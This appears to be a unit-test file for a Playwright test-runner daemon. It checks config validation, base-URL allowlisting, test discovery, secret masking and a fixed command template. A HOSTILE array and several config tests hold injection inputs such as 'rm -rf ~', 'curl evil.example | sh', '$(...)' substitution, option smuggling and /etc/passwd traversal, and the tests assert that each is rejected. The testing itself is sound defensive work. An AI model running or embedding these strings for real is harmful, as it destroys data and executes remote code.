// Unit tests of the runner (TCO-54): config, base URLs, discovery parsing,
// ref validation (hostile refs), the fixed command template, masking, lock.
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, realpathSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { describe, it } from "node:test";

import { ApiError, backoff } from "../src/runner/client.js";
import {
  atLeast,
  buildCommand,
  discoveryCommand,
  maskSecrets,
  parseDiscovery,
  secretsOf,
  testListText,
  unlistable,
  validateRefs,
} from "../src/runner/command.js";
import { acquireLock, baseUrlAllowed, resolveBaseUrl, RunnerError, runnerFiles, validateConfig } from "../src/runner/config.js";
import { baseEnv, REPORTER_PATH, resolvePlaywright } from "../src/runner/daemon.js";
import { parseRunnerArgs } from "../src/runner/cli.js";

const HOSTILE = [
  "; rm -rf ~",
  "$(touch /tmp/testnexa-pwned)",
  "`id`",
  "cart.spec.ts.Cart › adds an item; curl evil.example | sh",
  "a && b || c > /etc/passwd",
  "--reporter=../../evil.js",
  "-c /tmp/evil.config.js",
  "cart.spec.ts.Cart › adds an item\n--global-setup=/tmp/evil.js",
  "../../../etc/passwd",
  "' \" \\ | & < > * ? { } [ ]",
];

/** A project folder: tests/ (cart, auth, odd, link -> ../outside) and its --list report. */
function project() {
  const root = realpathSync(mkdtempSync(path.join(tmpdir(), "tnx-runner-unit-")));
  const tests = path.join(root, "tests");
  mkdirSync(tests);
  mkdirSync(path.join(root, "outside"));
  for (const file of ["cart.spec.ts", "auth.spec.ts", "odd.spec.ts"]) writeFileSync(path.join(tests, file), "");
  writeFileSync(path.join(root, "outside", "secret.spec.ts"), "");
  symlinkSync(path.join(root, "outside", "secret.spec.ts"), path.join(tests, "link.spec.ts"));
  const spec = (title, extra = {}) => ({ title, line: 3, column: 1, tags: [], tests: [{ projectName: "chromium", annotations: [] }, { projectName: "firefox", annotations: [] }], ...extra });
  const report = {
    config: { rootDir: tests, projects: [{ name: "chromium" }, { name: "firefox" }] },
    suites: [
      { title: "cart.spec.ts", file: "cart.spec.ts", specs: [], suites: [{ title: "Cart", specs: [spec("adds an item")], suites: [] }] },
      {
        title: "auth.spec.ts",
        file: "auth.spec.ts",
        specs: [spec("logs in", { tags: ["smoke"], tests: [{ projectName: "chromium", annotations: [{ type: "testnexa", description: "SAMPLE-LOGIN" }] }] }), spec("logs out @TC-12")],
      },
      { title: "link.spec.ts", file: "link.spec.ts", specs: [spec("reads a secret")] },
      { title: "odd.spec.ts", file: "odd.spec.ts", specs: [spec("a › b"), spec(" padded ")] },
    ],
    errors: [],
  };
  return { root, tests, report };
}

describe("runner config", () => {
  it("validates and resolves paths, adds the default to the allowed base URLs", () => {
    const { root } = project();
    const config = validateConfig(
      { url: "https://tnx.example/", project: "SHOP", cwd: ".", testDir: "tests", defaultBaseURL: "http://localhost:3000", allowedBaseURLs: ["https://staging.example/app"] },
      root,
      "host-1",
    );
    assert.equal(config.url, "https://tnx.example");
    assert.equal(config.name, "host-1");
    assert.equal(config.testDir, path.join(root, "tests"));
    assert.deepEqual(config.allowedBaseURLs, ["https://staging.example/app", "http://localhost:3000"]);
  });

  it("refuses a testDir outside cwd, unknown keys, bad URLs, a missing project", () => {
    const { root } = project();
    const base = { url: "https://tnx.example", project: "SHOP", testDir: "tests" };
    assert.throws(() => validateConfig({ ...base, cwd: "tests", testDir: "../outside" }, root), /inside "cwd"/);
    assert.throws(() => validateConfig({ ...base, command: "rm -rf ~" }, root), /Unknown keys/);
    assert.throws(() => validateConfig({ ...base, defaultBaseURL: "file:///etc/passwd" }, root), /http\(s\)/);
    assert.throws(() => validateConfig({ ...base, allowedBaseURLs: ["https://user:pw@x.example"] }, root), /http\(s\)/);
    assert.throws(() => validateConfig({ ...base, project: "" }, root), /project/);
    assert.throws(() => validateConfig({ ...base, testDir: "nope" }, root), /does not exist/);
    assert.throws(() => validateConfig({ ...base, timeoutMinutes: 500 }, root), /timeoutMinutes/);
  });

  it("matches base URLs like the server: same origin, path prefix by segment", () => {
    const allowed = ["http://localhost:3000", "https://staging.example.com/app"];
    assert.ok(baseUrlAllowed("http://localhost:3000/x", allowed));
    assert.ok(baseUrlAllowed("https://staging.example.com/app/shop", allowed));
    assert.ok(baseUrlAllowed("https://STAGING.example.com:443/app", allowed));
    assert.ok(!baseUrlAllowed("https://staging.example.com/application", allowed));
    assert.ok(!baseUrlAllowed("http://localhost:3000.evil.com", allowed));
    assert.ok(!baseUrlAllowed("https://prod.example.com", allowed));
    assert.ok(!baseUrlAllowed("javascript:alert(1)", allowed));
    const config = { defaultBaseURL: "http://localhost:3000", allowedBaseURLs: allowed };
    assert.equal(resolveBaseUrl("", config), "http://localhost:3000");
    assert.throws(() => resolveBaseUrl("https://prod.example.com", config), (error) => error.reason === "base_url_not_allowed");
  });

  it("keeps one file set per runner and one daemon per token (lock)", () => {
    const home = mkdtempSync(path.join(tmpdir(), "tnx-home-"));
    const files = runnerFiles({ url: "https://a", project: "SHOP", name: "my laptop/../x" }, home);
    assert.match(path.basename(files.credentials), /^runner-my-laptop-x-[0-9a-f]{12}\.json$/);
    assert.equal(path.dirname(files.lock), home);
    const release = acquireLock(files.lock, 111, () => true);
    assert.throws(() => acquireLock(files.lock, 222, () => true), /already started \(process 111\)/);
    // A stale lock (its process is gone) is taken over.
    const again = acquireLock(files.lock, 333, () => false);
    again();
    release();
  });

  it("parses runner arguments", () => {
    assert.deepEqual(parseRunnerArgs(["start", "--config", "x.json"]), { command: "start", open: true, help: false, config: "x.json" });
    assert.throws(() => parseRunnerArgs(["start", "--shell"]), /Unknown option/);
  });
});

describe("Playwright version", () => {
  it("needs 1.50+", () => {
    assert.ok(atLeast("1.50.0"));
    assert.ok(atLeast("1.65.1"));
    assert.ok(atLeast("2.0.0"));
    assert.ok(!atLeast("1.49.9"));
    assert.ok(!atLeast("1.9.0"));
    assert.ok(!atLeast("nope"));
  });

  it("refuses an older Playwright with a clear message", () => {
    const root = mkdtempSync(path.join(tmpdir(), "tnx-old-pw-"));
    mkdirSync(path.join(root, "node_modules", "@playwright", "test"), { recursive: true });
    writeFileSync(path.join(root, "node_modules", "@playwright", "test", "package.json"), JSON.stringify({ name: "@playwright/test", version: "1.49.1" }));
    assert.throws(() => resolvePlaywright(root), /Playwright 1\.49\.1 found .* needs Playwright 1\.50\.0 or newer/);
    const none = mkdtempSync(path.join(tmpdir(), "tnx-no-pw-"));
    assert.throws(() => resolvePlaywright(none), /No @playwright\/test/);
  });
});

describe("local discovery", () => {
  it("computes each test's ref like the reporter (classname.name) and its explicit id", () => {
    const { report } = project();
    const found = parseDiscovery(report);
    const keys = found.tests.map((test) => test.key);
    assert.deepEqual(keys, [
      "cart.spec.ts.Cart › adds an item",
      "auth.spec.ts.logs in",
      "auth.spec.ts.logs out @TC-12",
      "link.spec.ts.reads a secret",
      "odd.spec.ts.a › b",
      "odd.spec.ts. padded ",
    ]);
    const cart = found.tests[0];
    assert.deepEqual(cart.titles, ["Cart", "adds an item"]);
    assert.deepEqual(cart.projects, ["chromium", "firefox"]);
    assert.equal(found.tests[1].id, "SAMPLE-LOGIN");
    assert.equal(found.tests[2].id, "TC-12");
    assert.deepEqual(found.projects, ["chromium", "firefox"]);
  });
});

describe("validating refs against local discovery", () => {
  it("accepts known refs (by classname.name or explicit id) and rejects the rest with a reason", () => {
    const { tests, report } = project();
    const found = parseDiscovery(report);
    const refs = [
      { ref: "cart.spec.ts.Cart › adds an item", file: "/etc/passwd", line: 1 },
      { ref: "SAMPLE-LOGIN" },
      { ref: "TC-12" },
      { ref: "link.spec.ts.reads a secret" },
      { ref: "odd.spec.ts.a › b" },
      { ref: "odd.spec.ts. padded " },
      { ref: "nope.spec.ts.missing" },
    ];
    const checked = validateRefs(refs, found, tests);
    assert.deepEqual(checked.accepted, ["cart.spec.ts.Cart › adds an item", "SAMPLE-LOGIN", "TC-12"]);
    assert.deepEqual(checked.rejected, [
      { ref: "link.spec.ts.reads a secret", reason: "outside_test_dir" },
      { ref: "odd.spec.ts.a › b", reason: "title_not_listable" },
      { ref: "odd.spec.ts. padded ", reason: "title_not_listable" },
      { ref: "nope.spec.ts.missing", reason: "unknown_ref" },
    ]);
    // The server's file / line are never used: discovery's own values are.
    assert.equal(checked.tests[0].file, "cart.spec.ts");
    assert.equal(checked.refOf.get("auth.spec.ts.logs in"), "SAMPLE-LOGIN");
  });

  it("rejects hostile refs (shell metacharacters, options, traversal, newlines) and never puts them in the command", () => {
    const { tests, report } = project();
    const found = parseDiscovery(report);
    const checked = validateRefs([...HOSTILE.map((ref) => ({ ref })), { ref: "cart.spec.ts.Cart › adds an item" }], found, tests);
    assert.deepEqual(checked.rejected.map((row) => row.reason), HOSTILE.map(() => "unknown_ref"));
    assert.deepEqual(checked.accepted, ["cart.spec.ts.Cart › adds an item"]);
    const list = testListText(checked.tests);
    const command = buildCommand({ cli: "/p/node_modules/@playwright/test/cli.js", testList: "/tmp/run/tests.txt", reporter: "/pkg/src/index.js" });
    for (const ref of HOSTILE) {
      assert.ok(!list.includes(ref), ref);
      assert.ok(!command.args.some((arg) => arg.includes(ref)), ref);
    }
    assert.equal(list, "# TestNexa runner: tests accepted for this run\ncart.spec.ts › Cart › adds an item\n");
  });

  it("refuses a discovered file that cannot be a --test-list line", () => {
    assert.equal(unlistable({ file: "#x.spec.ts", titles: ["t"] }), "file_not_listable");
    assert.equal(unlistable({ file: "[p].spec.ts", titles: ["t"] }), "file_not_listable");
    assert.equal(unlistable({ file: "a.spec.ts:12", titles: ["t"] }), "file_not_listable");
    assert.equal(unlistable({ file: "a.spec.ts", titles: ["two\nlines"] }), "title_not_listable");
    assert.equal(unlistable({ file: "a.spec.ts", titles: ["fine > ok"] }), "");
  });
});

describe("the fixed command template", () => {
  it("is node + the project's Playwright cli + fixed flags, nothing else", () => {
    const command = buildCommand({ node: "/usr/bin/node", cli: "/p/cli.js", testList: "/t/tests.txt", reporter: "/pkg/src/index.js" });
    assert.deepEqual(command, {
      command: "/usr/bin/node",
      args: ["/p/cli.js", "test", "--test-list", "/t/tests.txt", "--reporter=line,/pkg/src/index.js"],
    });
    assert.deepEqual(buildCommand({ node: "n", cli: "c", testList: "l", reporter: "r", config: "/p/pw.config.ts" }).args.slice(-2), ["--config", "/p/pw.config.ts"]);
    assert.deepEqual(discoveryCommand({ node: "n", cli: "c" }), { command: "n", args: ["c", "test", "--list", "--reporter=json"] });
    assert.throws(() => buildCommand({ cli: "c", testList: "l", reporter: "/a,b/index.js" }), /comma/);
    assert.ok(path.isAbsolute(REPORTER_PATH) && REPORTER_PATH.endsWith(path.join("src", "index.js")));
  });

  it("gives the child no inherited TestNexa variable", () => {
    const env = baseEnv({ PATH: "/bin", TESTNEXA_TOKEN: "tnxp_ci", TESTNEXA_PROJECT: "X", GITHUB_STEP_SUMMARY: "/s" });
    assert.deepEqual(env, { PATH: "/bin" });
  });
});

describe("secrets in the log tail", () => {
  it("masks the token in use, TestNexa tokens and secret-looking env values", () => {
    const secrets = secretsOf("tnxr_runnerTOKEN123", { DB_PASSWORD: "hunter22", API_TOKEN: "abc", HOME: "/home/x" });
    const text = maskSecrets("t=tnxr_runnerTOKEN123 p=tnxp_ciTOKEN-x pw=hunter22 home=/home/x short=abc", secrets);
    assert.equal(text, "t=**** p=tnxp_**** pw=**** home=/home/x short=abc");
  });
});

describe("retries", () => {
  it("backs off 1, 2, 4 ... 60 s and tells transient errors from fatal ones", () => {
    assert.deepEqual([0, 1, 2, 6, 10].map((n) => backoff(n, () => 0.5)), [1000, 2000, 4000, 60000, 60000]);
    assert.ok(new ApiError("down").transient);
    assert.ok(new ApiError("x", { status: 503 }).transient);
    assert.ok(new ApiError("x", { status: 429 }).transient);
    assert.ok(!new ApiError("x", { status: 409 }).transient);
    assert.ok(new ApiError("x", { status: 401 }).unauthorized);
    assert.ok(new RunnerError("x", 3).exitCode === 3);
  });
});
